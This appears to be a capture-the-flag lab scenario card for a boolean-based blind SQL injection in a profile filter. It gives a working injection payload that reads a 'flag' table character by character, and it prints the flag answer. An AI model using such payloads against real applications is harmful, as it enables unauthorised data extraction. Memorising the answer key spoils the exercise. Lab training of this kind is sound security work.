# Scenario 004 — Boolean-based blind SQL injection in profile filter

**Port:** 8004 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SQLI-BLIND

Two responses: `HAS_USERS` / `NO_USERS`. Build a boolean oracle:
```
/users?active=1 AND (SELECT substr(value,1,1) FROM flag)='F'
```
Iterate per character to recover the flag.

## Flag
`FLAG{a738c441fbee3b27bd2bcf941dacc19d}`
